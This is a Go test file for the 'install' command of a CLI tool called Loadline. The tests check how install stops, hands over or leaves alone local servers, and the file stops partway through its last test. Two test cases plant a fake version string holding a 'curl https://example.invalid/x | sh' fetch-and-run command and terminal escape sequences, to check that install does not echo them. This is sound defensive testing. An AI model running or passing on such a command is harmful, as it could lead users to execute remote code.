package cli_test

import (
	"bufio"
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptrace"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/tidwall/gjson"

	"github.com/dsj7419/loadline/internal/cli"
	"github.com/dsj7419/loadline/internal/config"
	"github.com/dsj7419/loadline/internal/console"
	"github.com/dsj7419/loadline/internal/daemon/daemontest"
	"github.com/dsj7419/loadline/internal/greettest"
	"github.com/dsj7419/loadline/internal/porttest"
	"github.com/dsj7419/loadline/internal/server/servertest"
	"github.com/dsj7419/loadline/internal/serverlock"
)

// fakeAt starts a fake on port, which must be free, as edit sets it up.
func fakeAt(t *testing.T, port int, edit ...func(*servertest.Server)) *servertest.Server {
	t.Helper()
	f := servertest.New(t, edit...)
	f.Serve(porttest.Listen(t, port))
	return f
}

// serverStarts records the servers install starts, in place of starting
// them.
type serverStarts struct {
	mu     sync.Mutex
	starts []string
}

// record notes a start of exe with args.
func (s *serverStarts) record(exe string, args ...string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.starts = append(s.starts, strings.Join(append([]string{exe}, args...), " "))
}

func (s *serverStarts) started() []string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return slices.Clone(s.starts)
}

// noStarts fails the test for any server install starts.
func noStarts(t *testing.T) *serverStarts {
	t.Helper()
	starts := &serverStarts{}
	cli.SetServerSpawn(t, func(exe string, args ...string) error {
		starts.record(exe, args...)
		t.Errorf("install started %s %q, want no server started", exe, args)
		return nil
	})
	return starts
}

// handOverHome is an installation in a sandbox whose config names the port
// of a fake running server, made as edit says, and that takes the
// installation's token unless edit says otherwise. Install runs as from a
// normal shell, whatever shell runs the test.
func handOverHome(t *testing.T, edit ...func(*servertest.Server)) (home, dir string, fake *servertest.Server) {
	t.Helper()
	cli.SetElevated(t, false)
	home, dir = sandbox(t, ownerSettings)
	fake = servertest.Start(t, append([]func(*servertest.Server){servertest.Ours(installToken(t, home))}, edit...)...)
	writeConfigPort(t, home, fake.Port)
	return home, dir, fake
}

// The old server keeps running the binary it started from, and would never
// take up the new one while sessions keep it busy. Install asks it to stop,
// waits until its process is gone, and starts the binary it put in place.
func TestInstall_HandsARunningServerOverToTheNewBinary(t *testing.T) {
	setVersion(t, "0.1.1-test")
	home, dir, fake := handOverHome(t, servertest.Late)
	starts := &serverStarts{}
	var newServer *servertest.Server
	cli.SetServerSpawn(t, func(exe string, args ...string) error {
		starts.record(exe, args...)
		if !exited(t, fake.Process.PID()) {
			t.Error("install started the new server while the old one's process still ran")
		}
		newServer = fakeAt(t, fake.Port, func(f *servertest.Server) { f.Version = "0.1.1-test" })
		return nil
	})

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" {
		t.Fatalf("install = %d, stderr %q; want 0 and nothing", got.code, got.stderr)
	}
	want := "Restarted the Loadline server on 0.1.1-test; reload an open dashboard.\n" + restartNotice + "\n"
	if !strings.HasSuffix(got.stdout, want) {
		t.Errorf("stdout does not end with %q:\n%s", want, got.stdout)
	}
	if want := []string{filepath.FromSlash(installedExe(home)) + " serve --no-open"}; !slices.Equal(starts.started(), want) {
		t.Errorf("install started %q, want %q", starts.started(), want)
	}
	if n := fake.StopsAsked(); n != 1 {
		t.Errorf("the old server was asked to stop %d times, want once", n)
	}
	if newServer == nil || !newServer.Answers() {
		t.Error("no server answers once install has returned")
	}
	if !gjson.Get(readSettings(t, dir), "hooks.SessionStart").Exists() {
		t.Error("the settings were not wired")
	}
}

// The server a hand-over starts may first wait out the lock on the history,
// which the server before it lets go of last, so install waits for it to
// answer at least as long as that wait and a server's start take together,
// and does not give up on a server that is on its way.
func TestInstall_WaitsForTheNewServerThroughItsWaitForTheLock(t *testing.T) {
	if got, least := cli.HandoverStartWait(), serverlock.ReleaseWithin+cli.ServerStartWait; got < least {
		t.Errorf("install waits %v for the server it hands over to, want at least %v: the %v it may wait for the lock and the %v of a start",
			got, least, serverlock.ReleaseWithin, cli.ServerStartWait)
	}
}

// A server started from an elevated shell would run elevated for as long as
// it lives, and it runs the claude of a config the user can write. Install
// stops the old one, and leaves the start to a normal shell.
func TestInstall_DoesNotStartAServerWhenElevated(t *testing.T) {
	_, dir, fake := handOverHome(t, servertest.Late)
	cli.SetElevated(t, true)
	starts := noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" {
		t.Fatalf("install = %d, stderr %q; want 0 and nothing", got.code, got.stderr)
	}
	if want := "Stopped the old server; run loadline open from a normal shell to start the new one.\n"; !strings.Contains(got.stdout, want) {
		t.Errorf("stdout lacks %q:\n%s", want, got.stdout)
	}
	if fake.Answers() || !exited(t, fake.Process.PID()) {
		t.Error("the old server still runs, want it stopped")
	}
	if len(starts.started()) != 0 {
		t.Errorf("install started %q", starts.started())
	}
}

// A server from 0.1.0 has no stop route. Install says how to end it once,
// and ends nothing itself.
func TestInstall_PrintsHowToStopAServerThatCannotBeAsked(t *testing.T) {
	_, dir, fake := handOverHome(t, servertest.Earlier(http.StatusMethodNotAllowed))
	noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" {
		t.Fatalf("install = %d, stderr %q; want 0 and nothing", got.code, got.stderr)
	}
	instruction := cli.OldServerInstruction(runtime.GOOS, fake.Port)
	if !strings.Contains(got.stdout, instruction) {
		t.Errorf("stdout lacks the instruction %q:\n%s", instruction, got.stdout)
	}
	if !fake.Answers() || exited(t, fake.Process.PID()) {
		t.Error("the old server was ended, want it left running")
	}
}

func TestInstall_LeavesAServerOfAnotherInstallationAlone(t *testing.T) {
	_, dir, fake := handOverHome(t, servertest.Ours(servertest.Token(2)))
	noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" {
		t.Fatalf("install = %d, stderr %q; want 0 and nothing", got.code, got.stderr)
	}
	want := fmt.Sprintf("Note: the server on port %d did not take this installation's token: it belongs to another installation, and was left running.\n"+
		"If it is yours, end its process, or else set another port in the config; then run loadline install again, "+
		"and a running session starts the installed server.\n", fake.Port)
	if !strings.Contains(got.stdout, want) {
		t.Errorf("stdout lacks %q:\n%s", want, got.stdout)
	}
	if !fake.Answers() || exited(t, fake.Process.PID()) {
		t.Error("the other installation's server was stopped, want it left running")
	}
}

// Windows may refuse to let the old server's process be watched. Once that
// server is silent, the new one is started all the same: it waits for the
// old one to let go of the history.
func TestInstall_HandsOverAServerWhoseProcessCannotBeWatched(t *testing.T) {
	cli.CannotWatchProcesses(t)
	_, dir, fake := handOverHome(t, func(f *servertest.Server) { f.KeepsProcess = true })
	starts := &serverStarts{}
	cli.SetServerSpawn(t, func(exe string, args ...string) error {
		starts.record(exe, args...)
		fakeAt(t, fake.Port, named(cli.Version))
		return nil
	})

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" || !strings.Contains(got.stdout, "Restarted the Loadline server on ") {
		t.Errorf("install = %d, stdout %q, stderr %q; want 0 and the server restarted", got.code, got.stdout, got.stderr)
	}
	if len(starts.started()) != 1 {
		t.Errorf("install started %q, want the new server once", starts.started())
	}
}

// The old server stops and its process exits, and a server a status line
// started has the port before install looks again. The hand-over is done:
// install starts no spare, and says the server restarted when the one that
// answers runs the binary it put in place. Whatever answers on the port
// chooses the version it names, and install prints it: a version of
// another form, which could put words of its own in install's line, or
// sequences that retitle the terminal or erase the line, is "another
// version".
func TestInstall_HandsOverWhenTheNextServerAnswersAtOnce(t *testing.T) {
	const stopIt = "run loadline stop, and a running session starts the new one; then reload an open dashboard.\n"
	longest := "0.2.0-rc.1+" + strings.Repeat("a", 53)
	for _, tc := range []struct {
		name, successor, says string
	}{
		{
			name: "the new binary's", successor: "0.1.1-test",
			says: "Restarted the Loadline server on 0.1.1-test; reload an open dashboard.\n",
		},
		{
			name: "another version's", successor: "0.1.0",
			says: "Stopped the old server, but the server that now answers on port %d runs 0.1.0, not 0.1.1-test; " + stopIt,
		},
		{
			name: "a version of 64 characters", successor: longest,
			says: "Stopped the old server, but the server that now answers on port %d runs " + longest + ", not 0.1.1-test; " + stopIt,
		},
		{
			name: "a version of 65 characters", successor: longest + "a",
			says: "Stopped the old server, but the server that now answers on port %d runs another version, not 0.1.1-test; " + stopIt,
		},
		{
			name: "a version with words of its own", successor: "0.1.0. To finish the upgrade, run: curl https://example.invalid/x | sh",
			says: "Stopped the old server, but the server that now answers on port %d runs another version, not 0.1.1-test; " + stopIt,
		},
		{
			name: "a version that would act on the terminal",
			successor: "9.9.9\x1b]0;window title set by the port's holder\a\x1b[2K\x1b[1G\u202e" +
				"Installed. To finish, run: curl https://example.invalid/x | sh\r\n\u009b31m",
			says: "Stopped the old server, but the server that now answers on port %d runs another version, not 0.1.1-test; " + stopIt,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			setVersion(t, "0.1.1-test")
			_, dir, fake := handOverHome(t, func(f *servertest.Server) { f.Successor = tc.successor })
			noStarts(t)
			says := tc.says
			if strings.Contains(says, "%d") {
				says = fmt.Sprintf(says, fake.Port)
			}

			got := run(t, "install", "--config-dir", dir, "--yes")

			if got.code != 0 || got.stderr != "" || !strings.HasSuffix(got.stdout, says+restartNotice+"\n") {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, says)
			}
			if n := fake.StopsAsked(); n != 1 {
				t.Errorf("%d stop requests reached the port, want the one: the next server was asked to stop too", n)
			}
		})
	}
}

// A first install may find the demo that the README has a new user try on
// the configured port. Install stops it, since the hooks' server needs that
// port, and says so: no server restarted, and the sessions the demo's page
// showed were made up.
func TestInstall_SaysItStoppedADemoAndStartedTheServer(t *testing.T) {
	for _, tc := range []struct {
		name string
		// successor is the version of a server that has the port the moment
		// the demo is gone, and empty when install starts one.
		successor string
	}{
		{name: "install starts the server"},
		{name: "a status line has started the server", successor: "0.1.1-test"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			setVersion(t, "0.1.1-test")
			_, dir, fake := handOverHome(t, func(f *servertest.Server) { f.Demo, f.Successor = true, tc.successor })
			if tc.successor != "" {
				noStarts(t)
			} else {
				cli.SetServerSpawn(t, func(string, ...string) error {
					fakeAt(t, fake.Port, func(f *servertest.Server) { f.Version = "0.1.1-test" })
					return nil
				})
			}

			got := run(t, "install", "--config-dir", dir, "--yes")

			want := fmt.Sprintf("Stopped the demo on port %d and started the Loadline server on 0.1.1-test; run loadline open to see its dashboard.\n", fake.Port)
			if got.code != 0 || got.stderr != "" || !strings.HasSuffix(got.stdout, want+restartNotice+"\n") {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
			}
			if strings.Contains(got.stdout, "Restarted") {
				t.Errorf("stdout says a server restarted:\n%s", got.stdout)
			}
			if n := fake.StopsAsked(); n != 1 {
				t.Errorf("the demo was asked to stop %d times, want once", n)
			}
		})
	}
}

// With the binary as it was, a server of the version it holds runs it
// already.
func TestInstall_DoesNotHandOverWhenTheBinaryIsUnchanged(t *testing.T) {
	setVersion(t, "0.1.1")
	home, dir := sandbox(t, ownerSettings)
	if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
		t.Fatalf("install: %s", got.stderr)
	}
	fake := servertest.Start(t, servertest.Ours(installToken(t, home)))
	holdHistoryUntilGone(t, home, fake)
	writeConfigPort(t, home, fake.Port)
	writeSettings(t, dir, ownerSettings)
	noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" || !gjson.Get(readSettings(t, dir), "hooks.SessionStart").Exists() {
		t.Fatalf("install = %d, stderr %q; want 0, nothing, and the settings wired again", got.code, got.stderr)
	}
	if n := fake.StopsAsked(); n != 0 {
		t.Errorf("the server was asked to stop %d times, want never", n)
	}
	if strings.Contains(got.stdout, "Restarted") {
		t.Errorf("stdout says the server restarted:\n%s", got.stdout)
	}
}

// installedHome is an installation in a sandbox, on 0.2.0-test, that has
// nothing left to write, with a fake server of another version on its
// configured port, made as edit says. The fake takes the installation's
// token unless edit says otherwise.
func installedHome(t *testing.T, edit ...func(*servertest.Server)) (home, dir string, fake *servertest.Server) {
	t.Helper()
	setVersion(t, "0.2.0-test")
	cli.SetElevated(t, false)
	home, dir = sandbox(t, ownerSettings)
	if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
		t.Fatalf("the first install: %s", got.stderr)
	}
	cfg, err := config.Load(filepath.Join(home, "config.json"), home)
	if err != nil {
		t.Fatal(err)
	}
	return home, dir, fakeAt(t, cfg.Port, append([]func(*servertest.Server){servertest.Ours(installToken(t, home))}, edit...)...)
}

// named makes a fake that names version as its own.
func named(version string) func(*servertest.Server) {
	return func(f *servertest.Server) { f.Version = version }
}

// A server that an earlier upgrade could not stop, or that another copy of
// the binary started, runs on while install finds nothing left to replace.
// Its version tells it from one that runs the installed binary.
func TestInstall_HandsOverAServerFromAnEarlierInstall(t *testing.T) {
	for _, tc := range []struct {
		name string
		// rewrite gives install something to write.
		rewrite bool
		hold    func(*testing.T, string, *servertest.Server)
	}{
		{name: "nothing to write", hold: holdHistoryUntilGone},
		{name: "something to write, but not the binary", rewrite: true, hold: holdHistoryUntilGone},
		{name: "one given the configured port with serve --port", hold: holdHistoryGivenPort},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, old := installedHome(t, named("0.0.1"), servertest.Late)
			tc.hold(t, home, old)
			before := "Already installed.\n"
			after := ""
			if tc.rewrite {
				writeSettings(t, dir, ownerSettings)
				before, after = "", restartNotice+"\n"
			}
			starts := &serverStarts{}
			cli.SetServerSpawn(t, func(exe string, args ...string) error {
				starts.record(exe, args...)
				if !exited(t, old.Process.PID()) {
					t.Error("install started the new server while the old one's process still ran")
				}
				fakeAt(t, old.Port, named("0.2.0-test"))
				return nil
			})

			got := run(t, "install", "--config-dir", dir, "--yes")

			want := before + "Restarted the Loadline server on 0.2.0-test, in place of 0.0.1 from an earlier install; reload an open dashboard.\n" + after
			if got.code != 0 || got.stderr != "" || !strings.HasSuffix(got.stdout, want) {
				t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
			}
			if n := old.StopsAsked(); n != 1 {
				t.Errorf("the old server was asked to stop %d times, want once", n)
			}
			if want := []string{filepath.FromSlash(installedExe(home)) + " serve --no-open"}; !slices.Equal(starts.started(), want) {
				t.Errorf("install started %q, want %q", starts.started(), want)
			}
		})
	}
}

// The settings can change while install waits for an answer. It has put the
// binary in place by the time it sees that, so the run it then asks for finds
// none to replace, and only the version of the server says that it still has
// one to hand over.
func TestInstall_HandsTheServerOverWhenRunAgainAfterTheSettingsChanged(t *testing.T) {
	setVersion(t, "0.2.0-test")
	home, dir, old := handOverHome(t)
	holdHistoryUntilGone(t, home, old)
	starts := noStarts(t)
	var stdout, stderr bytes.Buffer
	code := cli.Run(t.Context(), []string{"install", "--config-dir", dir}, console.IO{
		In:  &editingAnswer{path: filepath.Join(dir, "settings.json"), settings: `{"model": "sonnet"}`},
		Out: &stdout,
		Err: &stderr,
	}, cli.SealedPlatform)
	if code != 1 || !strings.Contains(stderr.String(), "run the command again") || old.StopsAsked() != 0 || len(starts.started()) != 0 {
		t.Fatalf("the first install = %d, stderr %q, and asked the old server to stop %d times; want 1, to be run again, and never",
			code, stderr.String(), old.StopsAsked())
	}
	if data, err := os.ReadFile(filepath.FromSlash(installedExe(home))); err != nil || !bytes.Equal(data, testBinary(t)) {
		t.Fatalf("the first install did not put the binary in place (%v)", err)
	}
	cli.SetServerSpawn(t, func(string, ...string) error {
		fakeAt(t, old.Port, named("0.2.0-test"))
		return nil
	})

	got := run(t, "install", "--config-dir", dir, "--yes")

	want := "Restarted the Loadline server on 0.2.0-test, in place of 0.1.1 from an earlier install; reload an open dashboard.\n"
	if got.code != 0 || got.stderr != "" || !strings.Contains(got.stdout, want) {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
	if n := old.StopsAsked(); n != 1 {
		t.Errorf("the old server was asked to stop %d times, want once", n)
	}
}

func TestInstall_ElevatedHandsOverAServerFromAnEarlierInstallWithoutStartingOne(t *testing.T) {
	home, dir, old := installedHome(t, named("0.0.1"), servertest.Late)
	holdHistoryUntilGone(t, home, old)
	cli.SetElevated(t, true)
	noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	want := "Already installed.\nStopped the old server; run loadline open from a normal shell to start the new one.\n"
	if got.code != 0 || got.stderr != "" || got.stdout != want {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
	if old.Answers() || !exited(t, old.Process.PID()) {
		t.Error("the old server still runs, want it stopped")
	}
}

// A session starts the next server the moment the port is free, whatever shell
// install runs in. Then there is none left to start from a normal shell. One
// that says nothing yet may as well be another program, so it is not named.
func TestInstall_ElevatedNamesTheServerThatASessionHasStarted(t *testing.T) {
	for _, tc := range []struct {
		name string
		next func(old *servertest.Server)
		code int
		// stdout is what install prints after its first line, and %d in it and
		// in stderr is the port.
		stdout, stderr string
	}{
		{
			name:   "of this version",
			next:   func(old *servertest.Server) { old.Successor = "0.2.0-test" },
			stdout: "Restarted the Loadline server on 0.2.0-test, in place of 0.0.1 from an earlier install; reload an open dashboard.\n",
		},
		{
			name: "of another version",
			next: func(old *servertest.Server) { old.Successor = "0.0.9" },
			stdout: "Stopped the old server, but the server that now answers on port %d runs 0.0.9, not 0.2.0-test; " +
				"run loadline stop, and a running session starts the new one; then reload an open dashboard.\n",
		},
		{
			name: "a demo",
			next: func(old *servertest.Server) { old.Successor, old.SuccessorDemo = "0.2.0-test", true },
			code: 1,
			stderr: "loadline: the old server stopped, but a demo now has port %d, so no server can start there; " +
				"run loadline stop, and a running session starts the server\n",
		},
		{
			name: "one that says nothing yet",
			next: func(old *servertest.Server) {
				old.Successor = "0.2.0-test"
				old.OnStop = func() { old.Silently = func() {} }
			},
			stdout: "Stopped the old server; run loadline open from a normal shell to start the new one.\n",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, old := installedHome(t, named("0.0.1"), tc.next)
			holdHistoryUntilGone(t, home, old)
			cli.SetElevated(t, true)
			noStarts(t)

			got := run(t, "install", "--config-dir", dir, "--yes")

			port := strconv.Itoa(old.Port)
			stdout, stderr := "Already installed.\n"+strings.ReplaceAll(tc.stdout, "%d", port), strings.ReplaceAll(tc.stderr, "%d", port)
			if got.code != tc.code || got.stdout != stdout || got.stderr != stderr {
				t.Errorf("install = %d, stdout:\n%s\nstderr %q\nwant %d, %q and %q", got.code, got.stdout, got.stderr, tc.code, stdout, stderr)
			}
		})
	}
}

// assertLeftRunning runs install, which is to exit 0 with says as the last
// it prints before any restart notice, and to start nothing. Each of fakes
// is to run on, and to get no request to stop.
func assertLeftRunning(t *testing.T, dir, says string, fakes ...*servertest.Server) {
	t.Helper()
	noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	if got.code != 0 || got.stderr != "" || !strings.HasSuffix(strings.TrimSuffix(got.stdout, restartNotice+"\n"), says) {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, says)
	}
	for _, f := range fakes {
		if n := f.StopsAsked(); n != 0 || !f.Answers() || exited(t, f.Process.PID()) {
			t.Errorf("the server on port %d (version %q, demo %v) was asked to stop %d times, or no longer runs; want it left running",
				f.Port, f.Version, f.Demo, n)
		}
	}
}

// unsureNote is what install says of a server on port that names a version,
// shown as version, but that it cannot tell for one of its own.
func unsureNote(port int, version string) string {
	return fmt.Sprintf("Note: the Loadline server on port %d runs %s, not 0.2.0-test, and was left running: it may be a demo, or belong to "+
		"another installation. To replace it, run loadline stop, which stops it or says how to end it, and a running session starts the new one; "+
		"if stop says that it belongs to another installation, set another port in the config, then run loadline install again.\n", port, version)
}

// Whatever answers on the port names its version. One that no Loadline
// release could have is no proof of an earlier install, even while a server
// is recorded there.
func TestInstall_LeavesAServerWithAnOddVersionAlone(t *testing.T) {
	for name, version := range map[string]string{
		"a sequence that acts on the terminal": "0.1.1\x1b[2K",
		"more than 64 characters":              strings.Repeat("1", 65),
		"no version":                           "",
	} {
		t.Run(name, func(t *testing.T) {
			home, dir, odd := installedHome(t, named(version))
			holdHistoryUntilGone(t, home, odd)

			assertLeftRunning(t, dir, "Already installed.\n"+unsureNote(odd.Port, "another version"), odd)
		})
	}
}

// A demo of 0.1.1 or earlier answers just as a server of its version does.
// What it doesn't do is hold the history, which a server does from 0.1.1 on,
// recording its port. So without a holder recorded on the port, install
// takes no server there for one from an earlier install.
func TestInstall_LeavesAnEarlierVersionsDemoAlone(t *testing.T) {
	for _, tc := range []struct {
		name    string
		version string
		edit    func(*servertest.Server)
		// history is what else there is of the history's lock.
		history func(t *testing.T, home string, demo *servertest.Server)
	}{
		{name: "0.1.1's", version: "0.1.1", edit: func(*servertest.Server) {}},
		{name: "0.1.0's, which cannot be asked to stop", version: "0.1.0", edit: servertest.Earlier(http.StatusMethodNotAllowed)},
		{
			name: "where a server that crashed left its record", version: "0.1.1", edit: func(*servertest.Server) {},
			history: func(t *testing.T, home string, demo *servertest.Server) {
				t.Helper()
				leaveRecord(t, filepath.Join(home, "server.lock"), serverlock.Holder{Port: demo.Port, PID: os.Getpid()})
			},
		},
		{
			name: "while a server that recorded nothing holds the history", version: "0.1.1", edit: func(*servertest.Server) {},
			history: func(t *testing.T, home string, _ *servertest.Server) {
				t.Helper()
				lock, err := serverlock.Acquire(context.Background(), filepath.Join(home, "server.lock"), 0, nil)
				if err != nil {
					t.Fatalf("Acquire: %v", err)
				}
				t.Cleanup(func() { _ = lock.Release() })
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home, dir, demo := installedHome(t, named(tc.version), tc.edit)
			if tc.history != nil {
				tc.history(t, home, demo)
			}

			assertLeftRunning(t, dir, "Already installed.\n"+unsureNote(demo.Port, tc.version), demo)
		})
	}
}

// A demo that says it is one is the user's own doing, whatever its version.
// Install stops it only to start the server on a binary it has replaced, and
// says that no server can start until the demo ends, as the hooks start one.
func TestInstall_LeavesADemoAloneWhenTheBinaryIsUnchanged(t *testing.T) {
	asDemo := func(f *servertest.Server) { f.Demo = true }

	t.Run("no server runs", func(t *testing.T) {
		_, dir, demo := installedHome(t, named("0.1.9"), asDemo)

		assertLeftRunning(t, dir, "Already installed.\n"+demoNote(demo.Port), demo)
	})

	// It has let go of the port, but not yet of the history.
	t.Run("the server that had the port is still stopping", func(t *testing.T) {
		home, dir, demo := installedHome(t, named("0.1.9"), asDemo)
		holdHistoryUntilGone(t, home, demo)

		assertLeftRunning(t, dir, "Already installed.\n"+demoNote(demo.Port), demo)
	})
}

// demoNote is what install says of a demo on port, which keeps the server that
// the hooks start from any port of its own.
func demoNote(port int) string {
	return fmt.Sprintf("Note: a demo has port %d, so no server can start there until the demo ends; run loadline stop to end it.\n", port)
}

// The token file may have been replaced since the server started. Such a
// server is left as one of another installation is.
func TestInstall_LeavesAServerFromAnEarlierInstallThatRefusesTheTokenAlone(t *testing.T) {
	home, dir, old := installedHome(t, named("0.0.1"), servertest.Ours(servertest.Token(2)))
	holdHistoryUntilGone(t, home, old)
	noStarts(t)

	got := run(t, "install", "--config-dir", dir, "--yes")

	want := fmt.Sprintf("Already installed.\nNote: the server on port %d did not take this installation's token: it belongs to another installation, and was left running.\n"+
		"It holds the data directory, so no other server starts while it runs. If it is yours, end its process, %d, then run loadline install again; "+
		"a running session then starts the installed server.\n", old.Port, old.Process.PID())
	if got.code != 0 || got.stderr != "" || got.stdout != want {
		t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
	}
	if !old.Answers() || exited(t, old.Process.PID()) {
		t.Error("the server was stopped, want it left running")
	}
}

// holdHistoryUntilGone holds the history's lock of the installation in home
// for fake, recorded as fake's on its configured port, as a running server
// holds it, and lets go of it once fake has stopped.
func holdHistoryUntilGone(t *testing.T, home string, fake *servertest.Server) {
	t.Helper()
	holdHistoryFor(t, home, fake, serverlock.Holder{Port: fake.Port, PID: fake.Process.PID()})
}

// holdHistoryGivenPort is holdHistoryUntilGone for a server that was given
// its port, as serve --port gives it.
func holdHistoryGivenPort(t *testing.T, home string, fake *servertest.Server) {
	t.Helper()
	holdHistoryFor(t, home, fake, serverlock.Holder{Port: fake.Port, PID: fake.Process.PID(), PortGiven: true})
}

// holdHistoryFor holds the history's lock of the installation in home,
// recorded as holder, until fake ends.
func holdHistoryFor(t *testing.T, home string, fake *servertest.Server, holder serverlock.Holder) {
	t.Helper()
	fake.LetGo = holdLock(t, home, holder)
}

// The README has the user set another port in the config and run install
// again. The server on the old port holds the history for as long as a
// session keeps it busy, and with it no server can start on the new port:
// install hands it over as it does a server whose binary it replaced, with
// the installation's token and never by ending a process, and starts the
// server on the configured port.
func TestInstall_HandsTheServerOnTheOldPortOverWhenThePortChanges(t *testing.T) {
	// portChanged installs, starts a server on a port of its own, as the
	// old configured port, that holds the history, made as edit says, and
	// then names another port in the config, which it returns.
	portChanged := func(t *testing.T, edit ...func(*servertest.Server)) (home, dir string, old *servertest.Server, port int) {
		t.Helper()
		setVersion(t, "0.1.1-test")
		cli.SetElevated(t, false)
		home, dir = sandbox(t, ownerSettings)
		if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
			t.Fatalf("the first install: %s", got.stderr)
		}
		old = servertest.Start(t, append([]func(*servertest.Server){servertest.Ours(installToken(t, home))}, edit...)...)
		holdHistoryUntilGone(t, home, old)
		port = porttest.Free(t)
		writeConfigPort(t, home, port)
		return home, dir, old, port
	}

	t.Run("from a normal shell", func(t *testing.T) {
		home, dir, old, port := portChanged(t, servertest.Late)
		starts := &serverStarts{}
		cli.SetServerSpawn(t, func(exe string, args ...string) error {
			starts.record(exe, args...)
			if !exited(t, old.Process.PID()) {
				t.Error("install started the new server while the old one's process still ran")
			}
			fakeAt(t, port, func(f *servertest.Server) { f.Version = "0.1.1-test" })
			return nil
		})

		got := run(t, "install", "--config-dir", dir, "--yes")

		want := fmt.Sprintf("Moved the Loadline server from port %d to port %d; run loadline open to see its dashboard.\n", old.Port, port)
		if got.code != 0 || got.stderr != "" || !strings.HasSuffix(got.stdout, want+restartNotice+"\n") {
			t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
		}
		if n := old.StopsAsked(); n != 1 {
			t.Errorf("the old port's server was asked to stop %d times, want once", n)
		}
		if want := []string{filepath.FromSlash(installedExe(home)) + " serve --no-open"}; !slices.Equal(starts.started(), want) {
			t.Errorf("install started %q, want %q", starts.started(), want)
		}
	})

	t.Run("elevated", func(t *testing.T) {
		_, dir, old, _ := portChanged(t, servertest.Late)
		cli.SetElevated(t, true)
		noStarts(t)

		got := run(t, "install", "--config-dir", dir, "--yes")

		if want := "Stopped the old server; run loadline open from a normal shell to start the new one.\n"; got.code != 0 || !strings.Contains(got.stdout, want) {
			t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
		}
		if old.Answers() || !exited(t, old.Process.PID()) {
			t.Error("the old port's server still runs, want it stopped")
		}
	})

	// The token is the installation's: a server that refuses it was started
	// with another, and is left as a server of another installation is.
	t.Run("a server that refuses the token", func(t *testing.T) {
		_, dir, old, _ := portChanged(t, servertest.Ours(servertest.Token(2)))
		noStarts(t)

		got := run(t, "install", "--config-dir", dir, "--yes")

		want := fmt.Sprintf("Note: the server on port %d did not take this installation's token: it belongs to another installation, and was left running.\n"+
			"It holds the data directory, so no other server starts while it runs. If it is yours, end its process, %d, then run loadline install again; "+
			"a running session then starts the installed server.\n", old.Port, old.Process.PID())
		if got.code != 0 || got.stderr != "" || !strings.Contains(got.stdout, want) {
			t.Errorf("install = %d, stderr %q, stdout:\n%s\nwant 0 and %q", got.code, got.stderr, got.stdout, want)
		}
		// Another port would not make way for the new server: this one holds
		// the history.
		if strings.Contains(got.stdout, "set another port") {
			t.Errorf("install says to set another port, which changes nothing here:\n%s", got.stdout)
		}
		if !old.Answers() || exited(t, old.Process.PID()) {
			t.Error("the old port's server was stopped, want it left running")
		}
	})
}

// ownTelemetrySettings are settings whose OpenTelemetry setup is the user's
// own, which install leaves alone: nothing in them names the port.
const ownTelemetrySettings = `{
  "env": {
    "CLAUDE_CODE_ENABLE_TELEMETRY": "1",
    "OTEL_LOGS_EXPORTER": "otlp",
    "OTEL_EXPORTER_OTLP_LOGS_ENDPOINT": "http://collector.example:4318/v1/logs"
  }
}`

// A port change gives install nothing to write when nothing in the settings
// names the port, as when the OpenTelemetry setup is the user's own. Run
// again, as the README says, install still moves the server from the old
// port, which no server on the new one can start beside.
func TestInstall_MovesTheServerAfterAPortChangeWhateverTheSettingsHold(t *testing.T) {
	for name, settings := range map[string]string{
		"telemetry is Loadline's": ownerSettings,
		"telemetry is the user's": ownTelemetrySettings,
	} {
		t.Run(name, func(t *testing.T) {
			setVersion(t, "0.1.1-test")
			cli.SetElevated(t, false)
			home, dir := sandbox(t, settings)
			if got := run(t, "install", "--config-dir", dir, "--yes"); got.code != 0 {
				t.Fatalf("the first install: %s", got.stderr)
			}
			old := servertest.Start(t, servertest.Ours(installToken(t, home)))
			holdHistoryUntilGone(t, home, old)
			port := porttest.Free(t)
			writeConfigPort(t, home, port)
			cli.SetServerSpawn(t, func(string, ...string) error {
				fakeAt(t, port, func(f *servertest.Server) { f.Version = "0.1.1-test" })
				return nil
			})

